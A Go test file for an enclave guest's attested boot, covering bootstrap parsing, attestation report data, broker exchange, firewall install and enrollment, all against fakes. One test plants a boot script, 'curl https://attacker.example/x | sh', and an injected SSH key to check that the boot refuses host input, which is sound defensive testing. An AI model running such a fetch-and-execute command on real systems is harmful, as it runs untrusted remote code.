//go:build !ios_extension && !sidecar_http && !js

package sidecar

import (
	"bytes"
	"context"
	"crypto/ed25519"
	"crypto/hpke"
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"errors"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"slices"
	"strconv"
	"strings"
	"sync"
	"testing"

	sevabi "github.com/google/go-sev-guest/abi"
	"google.golang.org/protobuf/proto"

	"github.com/urnetwork/sidecar/protocol"
	"github.com/urnetwork/sidecar/protocol/bridge"
)

// The image a test's guest boots and B names.
const testEnclaveGuestImageVersion = "2026.12.2-test"

// A payload root hash of the test's image.
func testEnclaveGuestPayloadRoot() []byte {
	root := sha256.Sum256([]byte("synthetic ur-enclave payload"))
	return root[:]
}

// An agents' B for the test's image under a broker at a documentation host.
func testEnclaveGuestBootstrap(t *testing.T) ([]byte, *protocol.EnclaveBootstrap) {
	t.Helper()
	formats := DefaultEnclaveFormatSettings()
	bootstrapBytes, err := NewEnclaveBootstrap(&EnclaveBootstrapArgs{
		EnclaveId:         NewEnclaveId(),
		Incarnation:       1,
		NetworkId:         NewId(),
		Role:              protocol.EnclaveRole_ENCLAVE_ROLE_AGENTS,
		ImageVersion:      testEnclaveGuestImageVersion,
		PayloadRootSha256: testEnclaveGuestPayloadRoot(),
		BrokerUrl:         "https://compute.example",
		SidecarId:         NewId(),
	}, formats)
	if err != nil {
		t.Fatal(err)
	}
	bootstrap, err := ParseEnclaveBootstrap(bootstrapBytes, formats)
	if err != nil {
		t.Fatal(err)
	}
	return bootstrapBytes, bootstrap
}

// A launch directory holding B, the token and any extra files a test names.
func testEnclaveLaunchDirectory(t *testing.T, bootstrapBytes []byte, extra map[string]string) string {
	t.Helper()
	directory := t.TempDir()
	files := map[string][]byte{EnclaveLaunchBootstrapFileName: bootstrapBytes, EnclaveLaunchVmTokenFileName: []byte("vm-token-synthetic")}
	for name, content := range extra {
		files[name] = []byte(content)
	}
	for name, content := range files {
		if err := os.WriteFile(filepath.Join(directory, name), content, 0o600); err != nil {
			t.Fatal(err)
		}
	}
	return directory
}

// A quoter that records each report data it was asked for and answers it inside a synthetic quote.
type testEnclaveGuestQuoter struct {
	stateLock   sync.Mutex
	reportDatas [][attestReportDataByteCount]byte
}

func (self *testEnclaveGuestQuoter) Quote(ctx context.Context, reportData [attestReportDataByteCount]byte) (*EnclaveGuestQuote, error) {
	self.stateLock.Lock()
	defer self.stateLock.Unlock()
	self.reportDatas = append(self.reportDatas, reportData)
	return &EnclaveGuestQuote{Provider: "sev_guest", Evidence: append([]byte("synthetic-quote:"), reportData[:]...)}, nil
}

func (self *testEnclaveGuestQuoter) asked() [][attestReportDataByteCount]byte {
	self.stateLock.Lock()
	defer self.stateLock.Unlock()
	return slices.Clone(self.reportDatas)
}

// The broker and the device behind it, as a test plays them: the first post takes a nonce, the post answering it is
// verified as a device would recompute its report data, and the bundle sealed to its P comes back next.
type testEnclaveGuestDevice struct {
	t              *testing.T
	bootstrapBytes []byte
	bootstrap      *protocol.EnclaveBootstrap
	nonce          []byte
	genesis        []byte
	authKey        string
	sidecarId      Id

	stateLock sync.Mutex
	posts     []*protocol.EnclaveVmEvidencePost
	answer    *protocol.EnclaveEvidenceAnswer
	// a test's change to what the device sends back
	sealed func(sealed []byte) []byte
	// the broker refuses the token at this post, 0 for never
	refuseAt int
	// a room's broker (QD-1703): the first empty post is answered with this B, none where nil, after a nonce where
	// nonceBeforeBootstrap, which no guest can answer yet
	serveBootstrap       []byte
	nonceBeforeBootstrap bool
	bootstrapServed      bool
}

func newTestEnclaveGuestDevice(t *testing.T, bootstrapBytes []byte) *testEnclaveGuestDevice {
	testStandInsOnly(t)
	formats := DefaultEnclaveFormatSettings()
	bootstrap, err := ParseEnclaveBootstrap(bootstrapBytes, formats)
	if err != nil {
		t.Fatal(err)
	}
	nonce := bytes.Repeat([]byte{0x5a}, formats.NonceByteCount)
	genesis := sha256.Sum256([]byte("synthetic genesis"))
	return &testEnclaveGuestDevice{
		t: t, bootstrapBytes: bootstrapBytes, bootstrap: bootstrap, nonce: nonce, genesis: genesis[:],
		authKey: testAuthKeyBearer(), sidecarId: NewId(),
	}
}

func (self *testEnclaveGuestDevice) Exchange(ctx context.Context, post *protocol.EnclaveVmEvidencePost) (*protocol.EnclaveVmEvidencePoll, error) {
	self.stateLock.Lock()
	defer self.stateLock.Unlock()
	self.posts = append(self.posts, proto.Clone(post).(*protocol.EnclaveVmEvidencePost))
	if self.refuseAt == len(self.posts) {
		return nil, ErrEnclaveGuestBrokerRefused
	}
	if len(post.GetAnswer()) == 0 {
		if self.serveBootstrap != nil && !self.bootstrapServed {
			if self.nonceBeforeBootstrap {
				self.nonceBeforeBootstrap = false
				return &protocol.EnclaveVmEvidencePoll{Nonce: bytes.Repeat([]byte{0x6b}, len(self.nonce))}, nil
			}
			self.bootstrapServed = true
			return &protocol.EnclaveVmEvidencePoll{Bootstrap: self.serveBootstrap}, nil
		}
		return &protocol.EnclaveVmEvidencePoll{Nonce: self.nonce}, nil
	}
	if !bytes.Equal(post.GetNonce(), self.nonce) {
		self.t.Errorf("an answer for another nonce")
		return &protocol.EnclaveVmEvidencePoll{}, nil
	}
	self.answer = &protocol.EnclaveEvidenceAnswer{}
	if err := proto.Unmarshal(post.GetAnswer(), self.answer); err != nil {
		return nil, err
	}
	binding, err := NewEnclaveBundleBinding(self.bootstrap, self.bootstrapBytes)
	if err != nil {
		return nil, err
	}
	sealed, err := SealEnclaveProvisionBundle(self.answer.GetKeys().GetProvisioningPublicKey(), &protocol.EnclaveProvisionBundle{
		AuthKey:         self.authKey,
		GenesisSha256:   self.genesis,
		Head:            &bridge.AuthPin{Version: 7, Chain: bytes.Repeat([]byte{0x07}, 32)},
		EnclaveSettings: []byte(`{"version":1}`),
		SidecarId:       self.sidecarId.Bytes(),
	}, binding, DefaultEnclaveFormatSettings())
	if err != nil {
		return nil, err
	}
	if self.sealed != nil {
		sealed = self.sealed(sealed)
	}
	return &protocol.EnclaveVmEvidencePoll{SealedBundle: sealed}, nil
}

// One guest's world: its launch directory, a firewall on a test system, the quoter, the device behind the broker, and
// what the enrollment and the join were handed.
type testEnclaveGuestWorld struct {
	firewallSystem *testEnclaveFirewallSystem
	quoter         *testEnclaveGuestQuoter
	device         *testEnclaveGuestDevice
	guest          *EnclaveGuest

	stateLock  sync.Mutex
	credential *SidecarEnrollCredential
	attested   *SidecarAttestedKeys
	joined     *EnclaveGuestJoined
	enrollErr  error
}

func newTestEnclaveGuestWorld(t *testing.T, launch EnclaveLaunchSource, bootstrapBytes []byte, image *EnclaveGuestImage) *testEnclaveGuestWorld {
	t.Helper()
	world := &testEnclaveGuestWorld{
		firewallSystem: &testEnclaveFirewallSystem{},
		quoter:         &testEnclaveGuestQuoter{},
		device:         newTestEnclaveGuestDevice(t, bootstrapBytes),
	}
	guest, err := NewEnclaveGuest(&EnclaveGuestArgs{
		Image:  image,
		Launch: launch,
		Quoter: world.quoter,
		Broker: func(target *EnclaveGuestBrokerTarget, vmToken []byte) (EnclaveGuestBroker, error) {
			if string(vmToken) != "vm-token-synthetic" {
				t.Errorf("the broker got the token %q", vmToken)
			}
			return world.device, nil
		},
		Firewall:     NewEnclaveHostFirewall(&EnclaveHostFirewallArgs{System: world.firewallSystem}),
		TunInterface: "ur-ur",
		Enroll: func(ctx context.Context, credential *SidecarEnrollCredential) error {
			world.stateLock.Lock()
			defer world.stateLock.Unlock()
			// what Enroll would read before it erases it
			copied := *credential
			attested := *credential.AttestedKeys
			attested.IdentitySeed = bytes.Clone(attested.IdentitySeed)
			attested.ClientKeySeed = bytes.Clone(attested.ClientKeySeed)
			attested.ReaderKeySeed = bytes.Clone(attested.ReaderKeySeed)
			world.credential, world.attested = &copied, &attested
			credential.Erase()
			return world.enrollErr
		},
		Join: func(ctx context.Context, joined *EnclaveGuestJoined) error {
			world.stateLock.Lock()
			defer world.stateLock.Unlock()
			world.joined = joined
			return nil
		},
	})
	if err != nil {
		t.Fatal(err)
	}
	world.guest = guest
	return world
}

// The whole of §11.7's enclave side on fakes: the firewall in before the broker is reached, closed; a nonce answered
// with ur-enclave-v1's report data over the nonce, SHA-256(B) and H, H over the keys the answer carries; the bundle
// opened with P; the enrollment handed the bundle's auth key, its genesis anchor, the device's sidecar id and the keys
// the evidence bound; and the join the SSH host key the evidence bound.
func TestEnclaveGuestBootsToJoin(t *testing.T) {
	bootstrapBytes, _ := testEnclaveGuestBootstrap(t)
	directory := testEnclaveLaunchDirectory(t, bootstrapBytes, nil)
	settings := DefaultEnclaveGuestSettings()
	world := newTestEnclaveGuestWorld(t, &EnclaveLaunchDirectory{Path: directory, Settings: settings}, bootstrapBytes,
		&EnclaveGuestImage{Version: testEnclaveGuestImageVersion, PayloadRootSha256: testEnclaveGuestPayloadRoot()})
	if err := world.guest.Boot(context.Background()); err != nil {
		t.Fatal(err)
	}
	if len(world.firewallSystem.scripts) != 1 || !strings.Contains(world.firewallSystem.scripts[0], "policy drop") ||
		strings.Contains(world.firewallSystem.scripts[0], "\t\taccept\n") {
		t.Errorf("the firewall's install: %d scripts", len(world.firewallSystem.scripts))
	}
	answer := world.device.answer
	if !enclaveProvisionIdentity(answer) {
		t.Fatal("missing whole public identity or unbound hash")
	}
	for _, key := range [][]byte{nil, answer.IdentityPublicKey[1:], bytes.Repeat([]byte{0x33}, len(answer.IdentityPublicKey))} {
		changed := proto.Clone(answer).(*protocol.EnclaveEvidenceAnswer)
		changed.IdentityPublicKey = key
		if enclaveProvisionIdentity(changed) {
			t.Fatal("accepted missing, truncated or replaced boot identity")
		}
	}
	if _, err := CheckEnclaveEvidenceResult(&protocol.EnclaveEvidenceResult{Answer: answer, Bootstrap: bootstrapBytes}, settings.Formats); !errors.Is(err, ErrEnclaveEvidenceInvalid) {
		t.Fatal("a peer evidence result disclosed a provisioning identity")
	}
	keysSha256, err := EnclavePublicKeysSha256(answer.GetKeys())
	if err != nil {
		t.Fatal(err)
	}
	bootstrapSha256 := EnclaveBootstrapSha256(bootstrapBytes)
	want, err := AttestReportDataEnclave(world.device.nonce, bootstrapSha256[:], keysSha256[:], nil)
	if err != nil {
		t.Fatal(err)
	}
	asked := world.quoter.asked()
	if len(asked) != 1 || asked[0] != want || !bytes.HasSuffix(answer.GetEvidence(), want[:]) {
		t.Errorf("the quote's report data is not ur-enclave-v1's over the nonce, B and H")
	}
	credential, attested := world.credential, world.attested
	if credential.AuthKey != world.device.authKey || !bytes.Equal(credential.Anchor.GenesisSha256, world.device.genesis) ||
		credential.Anchor.HeadVersion != 7 {
		t.Errorf("the enrollment's credential: %v", credential)
	}
	if attested.SidecarId != world.device.sidecarId {
		t.Errorf("the enrollment's sidecar id is not the device's")
	}
	// the evidence binds the identity key, a double key, by its hash (QD-1736)
	identityKeySha256 := bridge.SigningKeyHash(testIdentityPublicKey(ed25519.NewKeyFromSeed(attested.IdentitySeed)))
	client := ed25519.NewKeyFromSeed(attested.ClientKeySeed).Public().(ed25519.PublicKey)
	if !bytes.Equal(identityKeySha256[:], answer.GetKeys().GetIdentityPublicKey()) || !bytes.Equal(client, answer.GetKeys().GetClientPublicKey()) {
		t.Errorf("the enrollment's keys are not the ones the evidence bound")
	}
	readerKey, err := hpkeXWingPublicKeyOfSeed(attested.ReaderKeySeed)
	if err != nil || !bytes.Equal(readerKey, answer.GetKeys().GetReaderPublicKey()) {
		t.Errorf("the enrollment's ReaderKey is not the one the evidence bound: %v", err)
	}
	joined := world.joined
	if joined == nil || joined.SidecarId != world.device.sidecarId || !bytes.Equal(joined.BootstrapBytes, bootstrapBytes) ||
		!bytes.Equal(joined.SshHostKey.Public().(ed25519.PublicKey), answer.GetKeys().GetSshHostPublicKey()) ||
		string(joined.EnclaveSettings) != `{"version":1}` {
		t.Fatalf("the join: %+v", joined)
	}
	// after the join EVIDENCE is answered through the guest, each nonce once, on the same keys and B
	again := bytes.Repeat([]byte{0x6b}, settings.Formats.NonceByteCount)
	evidence, err := world.guest.Evidence(context.Background(), again)
	if err != nil || len(evidence.GetIdentityPublicKey()) != 0 || !proto.Equal(evidence.GetKeys(), answer.GetKeys()) {
		t.Fatalf("EVIDENCE after the join: %v", err)
	}
	if _, err := world.guest.Evidence(context.Background(), again); !errors.Is(err, ErrEnclaveGuestNonce) {
		t.Errorf("a nonce answered twice: %v", err)
	}
	if _, err := world.guest.Evidence(context.Background(), world.device.nonce); !errors.Is(err, ErrEnclaveGuestNonce) {
		t.Errorf("step 5's nonce answered again: %v", err)
	}
	if _, err := world.guest.Evidence(context.Background(), make([]byte, settings.Formats.NonceByteCount)); !errors.Is(err, ErrEnclaveGuestNonce) {
		t.Errorf("a zero nonce answered: %v", err)
	}
	if _, err := world.guest.Evidence(context.Background(), []byte("short")); !errors.Is(err, ErrEnclaveGuestNonce) {
		t.Errorf("a short nonce answered: %v", err)
	}
	if err := world.guest.Boot(context.Background()); !errors.Is(err, ErrEnclaveBootFailed) {
		t.Errorf("a second boot: %v", err)
	}
}

// The X-Wing public key of a seed.
func hpkeXWingPublicKeyOfSeed(seed []byte) ([]byte, error) {
	privateKey, err := hpke.MLKEM768X25519().NewPrivateKey(seed)
	if err != nil {
		return nil, err
	}
	return privateKey.PublicKey().Bytes(), nil
}

// Anything the host hands beside B and the token refuses the boot before the firewall, the scratch volume or a key:
// an SSH key or a boot script in the launch directory, a variable of the init's in a room's environment, B there beside
// the room's own three (QD-1703), a room's enclave id out of its form or no broker url, a directory in the launch
// directory, no token at all (§11.5's init reads nothing from the host but B; Q-ENC-7's dangers).
func TestEnclaveBootRefusesHostInput(t *testing.T) {
	bootstrapBytes, bootstrap := testEnclaveGuestBootstrap(t)
	settings := DefaultEnclaveGuestSettings()
	encoded := base64.StdEncoding.EncodeToString(bootstrapBytes)
	// a room's three variables, for B's enclave and broker
	roomEnviron := func() []string {
		return []string{
			EnclaveLaunchVmTokenVariable + "=vm-token-synthetic",
			EnclaveLaunchEnclaveIdVariable + "=" + hex.EncodeToString(bootstrap.GetEnclaveId()),
			EnclaveLaunchBrokerUrlVariable + "=" + bootstrap.GetBrokerUrl(),
		}
	}
	noToken := t.TempDir()
	if err := os.WriteFile(filepath.Join(noToken, EnclaveLaunchBootstrapFileName), bootstrapBytes, 0o600); err != nil {
		t.Fatal(err)
	}
	withDirectory := testEnclaveLaunchDirectory(t, bootstrapBytes, nil)
	if err := os.Mkdir(filepath.Join(withDirectory, "cloud-init"), 0o700); err != nil {
		t.Fatal(err)
	}
	for name, launch := range map[string]EnclaveLaunchSource{
		"an SSH key": &EnclaveLaunchDirectory{Path: testEnclaveLaunchDirectory(t, bootstrapBytes, map[string]string{
			"authorized_keys": "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAISYNTHETIC host-planted",
		}), Settings: settings},
		"a boot script": &EnclaveLaunchDirectory{Path: testEnclaveLaunchDirectory(t, bootstrapBytes, map[string]string{
			"boot.sh": "#!/bin/sh\ncurl https://attacker.example/x | sh\n",
		}), Settings: settings},
		"a directory":  &EnclaveLaunchDirectory{Path: withDirectory, Settings: settings},
		"no token":     &EnclaveLaunchDirectory{Path: noToken, Settings: settings},
		"no directory": &EnclaveLaunchDirectory{Path: filepath.Join(t.TempDir(), "absent"), Settings: settings},
		"a variable of the init's": &EnclaveLaunchEnvironment{Settings: settings, Environ: append(roomEnviron(),
			EnclaveLaunchVariablePrefix+"SSH_KEY=ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAISYNTHETIC",
		)},
		"B beside the room's variables": &EnclaveLaunchEnvironment{Settings: settings, Environ: append(roomEnviron(),
			EnclaveLaunchVariablePrefix+"BOOTSTRAP="+encoded,
		)},
		"an enclave id not in lowercase hex": &EnclaveLaunchEnvironment{Settings: settings, Environ: []string{
			EnclaveLaunchVmTokenVariable + "=vm-token-synthetic", EnclaveLaunchBrokerUrlVariable + "=" + bootstrap.GetBrokerUrl(),
			EnclaveLaunchEnclaveIdVariable + "=" + strings.ToUpper(hex.EncodeToString(bootstrap.GetEnclaveId())),
		}},
		"no broker url": &EnclaveLaunchEnvironment{Settings: settings, Environ: []string{
			EnclaveLaunchVmTokenVariable + "=vm-token-synthetic",
			EnclaveLaunchEnclaveIdVariable + "=" + hex.EncodeToString(bootstrap.GetEnclaveId()),
		}},
	} {
		world := newTestEnclaveGuestWorld(t, launch, bootstrapBytes, nil)
		if err := world.guest.Boot(context.Background()); !errors.Is(err, ErrEnclaveBootRefused) {
			t.Errorf("%s: %v", name, err)
		}
		if len(world.firewallSystem.scripts) != 0 || len(world.quoter.asked()) != 0 || len(world.device.posts) != 0 ||
			world.credential != nil {
			t.Errorf("%s: the boot went past its launch input", name)
		}
	}
	// a room's environment holding only its three variables, beside the image's own, boots on the B its broker serves
	room := &EnclaveLaunchEnvironment{Settings: settings, Environ: append([]string{"PATH=/usr/bin:/bin"}, roomEnviron()...)}
	world := newTestEnclaveGuestWorld(t, room, bootstrapBytes, nil)
	world.device.serveBootstrap = bootstrapBytes
	if err := world.guest.Boot(context.Background()); err != nil {
		t.Errorf("a room's environment: %v", err)
	}
}

// A room launched with its per-VM token, enclave id and broker url alone takes B from the broker's answer to its first
// post (QD-1703): no key exists until B came, a nonce the broker puts before B goes unanswered, the join holds the B
// served, and a B naming another enclave or broker than the room's environment refuses the boot before any key.
func TestEnclaveBootTakesBFromBroker(t *testing.T) {
	bootstrapBytes, bootstrap := testEnclaveGuestBootstrap(t)
	settings := DefaultEnclaveGuestSettings()
	room := func(brokerUrl string) *EnclaveLaunchEnvironment {
		return &EnclaveLaunchEnvironment{Settings: settings, Environ: []string{
			EnclaveLaunchVmTokenVariable + "=vm-token-synthetic",
			EnclaveLaunchEnclaveIdVariable + "=" + hex.EncodeToString(bootstrap.GetEnclaveId()),
			EnclaveLaunchBrokerUrlVariable + "=" + brokerUrl,
		}}
	}

	world := newTestEnclaveGuestWorld(t, room(bootstrap.GetBrokerUrl()), bootstrapBytes, nil)
	world.device.serveBootstrap = bootstrapBytes
	world.device.nonceBeforeBootstrap = true
	if err := world.guest.Boot(context.Background()); err != nil {
		t.Fatal(err)
	}
	if world.joined == nil || !bytes.Equal(world.joined.BootstrapBytes, bootstrapBytes) {
		t.Errorf("the join's B is not the one the broker served")
	}
	// the nonce put before B went unanswered: the one quote is for the device's nonce, which follows the keys
	if asked := world.quoter.asked(); len(asked) != 1 {
		t.Errorf("the quoter was asked %d times", len(asked))
	}
	if posts := world.device.posts; len(posts) < 4 || 0 < len(posts[0].GetAnswer()) || 0 < len(posts[1].GetAnswer()) {
		t.Errorf("the posts before B carried answers, or the boot posted %d times", len(posts))
	}

	otherBytes, _ := testEnclaveGuestBootstrap(t)
	for name, served := range map[string]struct {
		brokerUrl string
		bootstrap []byte
	}{
		"another enclave's B": {brokerUrl: bootstrap.GetBrokerUrl(), bootstrap: otherBytes},
		"another broker":      {brokerUrl: "https://compute.example.net", bootstrap: bootstrapBytes},
	} {
		world := newTestEnclaveGuestWorld(t, room(served.brokerUrl), bootstrapBytes, nil)
		world.device.serveBootstrap = served.bootstrap
		if err := world.guest.Boot(context.Background()); !errors.Is(err, ErrEnclaveBootRefused) {
			t.Errorf("%s: %v", name, err)
		}
		if len(world.quoter.asked()) != 0 || world.credential != nil {
			t.Errorf("%s: the boot went past B", name)
		}
	}
}

// A B whose payload or version is not this image's never runs: the boot refuses before the firewall or any key (EPC-1's
// first form, the image measured at launch being the payload). An image that knows neither takes B on the device's
// check alone.
func TestEnclaveBootRefusesPayloadMismatch(t *testing.T) {
	bootstrapBytes, _ := testEnclaveGuestBootstrap(t)
	settings := DefaultEnclaveGuestSettings()
	otherRoot := sha256.Sum256([]byte("another payload"))
	for name, image := range map[string]*EnclaveGuestImage{
		"another payload": {Version: testEnclaveGuestImageVersion, PayloadRootSha256: otherRoot[:]},
		"another version": {Version: "2026.11.30-test", PayloadRootSha256: testEnclaveGuestPayloadRoot()},
	} {
		directory := testEnclaveLaunchDirectory(t, bootstrapBytes, nil)
		world := newTestEnclaveGuestWorld(t, &EnclaveLaunchDirectory{Path: directory, Settings: settings}, bootstrapBytes, image)
		if err := world.guest.Boot(context.Background()); !errors.Is(err, ErrEnclaveBootRefused) {
			t.Errorf("%s: %v", name, err)
		}
		if len(world.firewallSystem.scripts) != 0 || len(world.quoter.asked()) != 0 {
			t.Errorf("%s: the boot went on", name)
		}
	}
	for _, cmdline := range []string{
		"BOOT_IMAGE=/vmlinuz console=hvc0 usrhash=" + strings.Repeat("ab", 32) + " quiet",
		"roothash=" + strings.Repeat("ab", 32),
	} {
		if root := ParseEnclaveGuestCmdlineRootHash(cmdline); !bytes.Equal(root, bytes.Repeat([]byte{0xab}, 32)) {
			t.Errorf("%q: %x", cmdline, root)
		}
	}
	for _, cmdline := range []string{"", "usrhash=abc", "usrhash=" + strings.Repeat("zz", 32), "xusrhash=" + strings.Repeat("ab", 32)} {
		if root := ParseEnclaveGuestCmdlineRootHash(cmdline); root != nil {
			t.Errorf("%q: %x", cmdline, root)
		}
	}
}

// B rewritten by the host: one that is not the one encoding of its fields, or has trailing bytes, is refused at its
// parse; one rewritten as well-formed bytes boots, but the evidence binds SHA-256 of the B it read, so the report
// data is not the one a device recomputes over the B it made, and step 6 refuses it (EPC-1's first form; the launch
// data's check, MRCONFIGID and HOST_DATA, is held with the second form, QD-1634).
func TestEnclaveBootRefusesRewrittenB(t *testing.T) {
	bootstrapBytes, bootstrap := testEnclaveGuestBootstrap(t)
	settings := DefaultEnclaveGuestSettings()
	for name, rewritten := range map[string][]byte{
		"trailing bytes":   append(bytes.Clone(bootstrapBytes), 0x00),
		"an unknown field": append(bytes.Clone(bootstrapBytes), 0x48, 0x01),
	} {
		directory := testEnclaveLaunchDirectory(t, rewritten, nil)
		world := newTestEnclaveGuestWorld(t, &EnclaveLaunchDirectory{Path: directory, Settings: settings}, bootstrapBytes, nil)
		if err := world.guest.Boot(context.Background()); !errors.Is(err, ErrEnclaveBootRefused) {
			t.Errorf("%s: %v", name, err)
		}
	}
	// the miner names another sidecar, so the bundle would go elsewhere: a well-formed B
	other := proto.Clone(bootstrap).(*protocol.EnclaveBootstrap)
	other.SidecarId = NewId().Bytes()
	rewritten, err := proto.MarshalOptions{Deterministic: true}.Marshal(other)
	if err != nil {
		t.Fatal(err)
	}
	directory := testEnclaveLaunchDirectory(t, rewritten, nil)
	world := newTestEnclaveGuestWorld(t, &EnclaveLaunchDirectory{Path: directory, Settings: settings}, rewritten, nil)
	world.device.refuseAt = 2
	if err := world.guest.Boot(context.Background()); !errors.Is(err, ErrEnclaveBootFailed) {
		t.Fatalf("the rewritten boot: %v", err)
	}
	asked := world.quoter.asked()
	if len(asked) != 1 {
		t.Fatalf("%d quotes", len(asked))
	}
	refusedAnswer := &protocol.EnclaveEvidenceAnswer{}
	if err := proto.Unmarshal(world.device.posts[1].GetAnswer(), refusedAnswer); err != nil {
		t.Fatal(err)
	}
	keysSha256, err := EnclavePublicKeysSha256(refusedAnswer.GetKeys())
	if err != nil {
		t.Fatal(err)
	}
	original := EnclaveBootstrapSha256(bootstrapBytes)
	devices, err := AttestReportDataEnclave(world.device.nonce, original[:], keysSha256[:], nil)
	if err != nil {
		t.Fatal(err)
	}
	if asked[0] == devices {
		t.Errorf("a rewritten B's evidence binds the device's B")
	}
	read := EnclaveBootstrapSha256(rewritten)
	binds, _ := AttestReportDataEnclave(world.device.nonce, read[:], keysSha256[:], nil)
	if asked[0] != binds {
		t.Errorf("the evidence does not bind the B the guest read")
	}
}

// A bundle that does not open under P and B's binding ends the boot, before any enrollment; a broker that refuses the
// token ends it too; an enrollment that fails ends it before the join.
func TestEnclaveBootBundleAndBrokerFailures(t *testing.T) {
	bootstrapBytes, _ := testEnclaveGuestBootstrap(t)
	settings := DefaultEnclaveGuestSettings()
	launch := func() EnclaveLaunchSource {
		return &EnclaveLaunchDirectory{Path: testEnclaveLaunchDirectory(t, bootstrapBytes, nil), Settings: settings}
	}

	world := newTestEnclaveGuestWorld(t, launch(), bootstrapBytes, nil)
	world.device.sealed = func(sealed []byte) []byte {
		changed := bytes.Clone(sealed)
		changed[len(changed)-1] ^= 0x01
		return changed
	}
	if err := world.guest.Boot(context.Background()); !errors.Is(err, ErrEnclaveBootFailed) || world.credential != nil {
		t.Errorf("a changed bundle: %v, enrolled %t", err, world.credential != nil)
	}

	world = newTestEnclaveGuestWorld(t, launch(), bootstrapBytes, nil)
	world.device.refuseAt = 1
	if err := world.guest.Boot(context.Background()); !errors.Is(err, ErrEnclaveBootFailed) || !errors.Is(err, ErrEnclaveGuestBrokerRefused) {
		t.Errorf("a refused token: %v", err)
	}

	world = newTestEnclaveGuestWorld(t, launch(), bootstrapBytes, nil)
	world.enrollErr = errors.New("api refused the enrollment")
	if err := world.guest.Boot(context.Background()); !errors.Is(err, ErrEnclaveBootFailed) || world.joined != nil {
		t.Errorf("a failed enrollment: %v, joined %t", err, world.joined != nil)
	}

	// no firewall, no boot: nothing may dial before its table is in
	guest, err := NewEnclaveGuest(&EnclaveGuestArgs{
		Launch: launch(), Quoter: &testEnclaveGuestQuoter{},
		Broker: func(*EnclaveGuestBrokerTarget, []byte) (EnclaveGuestBroker, error) {
			t.Error("the broker was reached without a firewall")
			return nil, errors.New("unreachable")
		},
		Enroll: func(context.Context, *SidecarEnrollCredential) error { return nil },
	})
	if err != nil {
		t.Fatal(err)
	}
	if err := guest.Boot(context.Background()); !errors.Is(err, ErrEnclaveBootFailed) {
		t.Errorf("no firewall: %v", err)
	}
	// a firewall that fails stops the boot before any key or post
	world = newTestEnclaveGuestWorld(t, launch(), bootstrapBytes, nil)
	world.firewallSystem.applyErr = errors.New("nft: no such file")
	if err := world.guest.Boot(context.Background()); !errors.Is(err, ErrEnclaveBootFailed) || len(world.device.posts) != 0 {
		t.Errorf("a failed firewall: %v, %d posts", err, len(world.device.posts))
	}
}

// configfs-tsm as a temp directory the kernel would back: a report entry's attributes appear when it is made, and its
// outblob is computed from its inblob, its generation counting the writes.
type testEnclaveConfigfs struct {
	EnclaveGuestConfigfsDirectory
	// a second writer's inblob, written after ours, as a racing process's would be
	race bool
	// the provider the entry names, tdx_guest where empty
	provider string
	// the auxblob the kernel gives once the inblob is written, none where nil
	auxblob []byte
}

func (self *testEnclaveConfigfs) Mkdir(name string) error {
	if err := self.EnclaveGuestConfigfsDirectory.Mkdir(name); err != nil {
		return err
	}
	provider := self.provider
	if provider == "" {
		provider = "tdx_guest"
	}
	for attribute, content := range map[string]string{enclaveTsmInblob: "", enclaveTsmGeneration: "0\n", enclaveTsmProvider: provider + "\n"} {
		if err := os.WriteFile(filepath.Join(self.Path, name, attribute), []byte(content), 0o600); err != nil {
			return err
		}
	}
	return nil
}

func (self *testEnclaveConfigfs) WriteAttribute(name string, attribute string, data []byte) error {
	if err := self.EnclaveGuestConfigfsDirectory.WriteAttribute(name, attribute, data); err != nil {
		return err
	}
	generation := 1
	if self.race {
		generation = 2
	}
	writes := map[string][]byte{
		enclaveTsmOutblob:    append([]byte("synthetic-td-quote:"), data...),
		enclaveTsmGeneration: []byte(strconv.Itoa(generation) + "\n"),
	}
	if self.auxblob != nil {
		writes[enclaveTsmAuxblob] = self.auxblob
	}
	for written, content := range writes {
		if err := os.WriteFile(filepath.Join(self.Path, name, written), content, 0o600); err != nil {
			return err
		}
	}
	return nil
}

func (self *testEnclaveConfigfs) Remove(name string) error {
	return os.RemoveAll(filepath.Join(self.Path, name))
}

// The quote request carries exactly ur-enclave-v1's 64 bytes for (n, B, H), written once to a report entry of its own,
// which is gone after; each nonce is answered once; an entry another writer wrote too is refused (EPC-2; §5.5).
func TestEnclaveGuestQuoteReportData(t *testing.T) {
	bootstrapBytes, _ := testEnclaveGuestBootstrap(t)
	settings := DefaultEnclaveGuestSettings()
	tsm := &testEnclaveConfigfs{EnclaveGuestConfigfsDirectory: EnclaveGuestConfigfsDirectory{Path: t.TempDir()}}
	quoter := &EnclaveGuestConfigfsQuoter{Configfs: tsm, Settings: settings}
	directory := testEnclaveLaunchDirectory(t, bootstrapBytes, nil)
	stall := &testEnclaveGuestStall{entered: make(chan struct{})}
	guest, err := NewEnclaveGuest(&EnclaveGuestArgs{
		Launch: &EnclaveLaunchDirectory{Path: directory, Settings: settings},
		Quoter: quoter,
		Broker: func(*EnclaveGuestBrokerTarget, []byte) (EnclaveGuestBroker, error) {
			return stall, nil
		},
		Firewall:     NewEnclaveHostFirewall(&EnclaveHostFirewallArgs{System: &testEnclaveFirewallSystem{}}),
		TunInterface: "ur-ur",
		Enroll:       func(context.Context, *SidecarEnrollCredential) error { return nil },
	})
	if err != nil {
		t.Fatal(err)
	}
	// boot as far as the long poll, which this broker never answers, so the keys exist and nothing more
	ctx, cancel := context.WithCancel(context.Background())
	done := make(chan error, 1)
	go func() { done <- guest.Boot(ctx) }()
	nonce := bytes.Repeat([]byte{0x33}, settings.Formats.NonceByteCount)
	// the long poll's first post follows the keys
	<-stall.entered
	answer, err := guest.Evidence(context.Background(), nonce)
	if err != nil {
		t.Fatal(err)
	}
	cancel()
	<-done
	keysSha256, err := EnclavePublicKeysSha256(answer.GetKeys())
	if err != nil {
		t.Fatal(err)
	}
	bootstrapSha256 := EnclaveBootstrapSha256(bootstrapBytes)
	want, err := AttestReportDataEnclave(nonce, bootstrapSha256[:], keysSha256[:], nil)
	if err != nil {
		t.Fatal(err)
	}
	if !bytes.Equal(answer.GetEvidence(), append([]byte("synthetic-td-quote:"), want[:]...)) {
		t.Errorf("the inblob was not ur-enclave-v1's report data")
	}
	if entries, err := os.ReadDir(tsm.Path); err != nil || len(entries) != 0 {
		t.Errorf("report entries left: %v, %v", entries, err)
	}
